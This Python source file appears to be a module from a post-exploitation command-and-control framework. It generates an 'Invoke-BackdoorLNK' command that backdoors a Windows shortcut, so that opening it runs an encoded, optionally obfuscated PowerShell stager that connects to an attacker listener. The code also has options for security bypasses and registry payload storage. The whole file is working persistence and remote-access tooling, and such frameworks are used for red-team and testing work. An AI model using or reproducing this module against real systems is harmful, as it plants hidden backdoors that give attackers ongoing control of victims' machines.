from simaptic.server.common import helpers
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.option_util import confine_to_downloads


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        # management options
        lnk_path = params["LNKPath"]
        ext_file = params["ExtFile"]
        cleanup = params["Cleanup"]

        # storage options
        reg_path = params["RegPath"]

        # staging options
        listener_name = params["Listener"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        status_msg = ""

        if not context.main_menu.listenersv2.get_active_listener_by_name(listener_name):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException("Invalid listener: " + listener_name)

        # generate the PowerShell one-liner with all of the proper options set
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name=listener_name,
            language="powershell",
            encode=False,
            obfuscate=launcher_obfuscate,
            obfuscation_command=launcher_obfuscate_command,
            user_agent=user_agent,
            proxy=proxy,
            proxy_creds=proxy_creds,
            bypasses=params["Bypasses"],
        )
        launcher = launcher.replace("$", "`$")

        script_end = "Invoke-BackdoorLNK "

        if cleanup:
            script_end += " -CleanUp"
            script_end += f" -LNKPath '{lnk_path}'"
            script_end += f" -RegPath '{reg_path}'"
            script_end += f"; \"Invoke-BackdoorLNK cleanup run on lnk path '{lnk_path}' and regPath {reg_path}\""

        else:
            if ext_file != "":
                # read in an external file as the payload and build a
                #   base64 encoded version as encScript
                ext_path = confine_to_downloads(ext_file, "ExtFile")
                if ext_path.exists():
                    file_data = ext_path.read_text()

                    # unicode-base64 encode the script for -enc launching
                    encScript = helpers.enc_powershell(file_data).decode("UTF-8")
                    status_msg += "using external file " + ext_file

                else:
                    raise ModuleValidationException(
                        "[!] File does not exist: " + ext_file
                    )

            elif not context.main_menu.listenersv2.get_active_listener_by_name(
                listener_name
            ):
                # not a valid listener, return nothing for the script
                raise ModuleValidationException(
                    "[!] Invalid listener: " + listener_name
                )

            else:
                # generate the PowerShell one-liner with all of the proper options set
                launcher = context.main_menu.stagergenv2.generate_launcher(
                    listener_name=listener_name,
                    language="powershell",
                    encode=True,
                    obfuscate=launcher_obfuscate,
                    obfuscation_command=launcher_obfuscate_command,
                    user_agent=user_agent,
                    proxy=proxy,
                    proxy_creds=proxy_creds,
                    bypasses=params["Bypasses"],
                )

                encScript = launcher.split(" ")[-1]
                status_msg += "using listener " + listener_name

            script_end += f" -LNKPath '{lnk_path}'"
            script_end += f" -EncScript '{encScript}'"
            script_end += f"; \"Invoke-BackdoorLNK run on path '{lnk_path}' with stager for listener '{listener_name}'\""

        return context.finish(script_end)
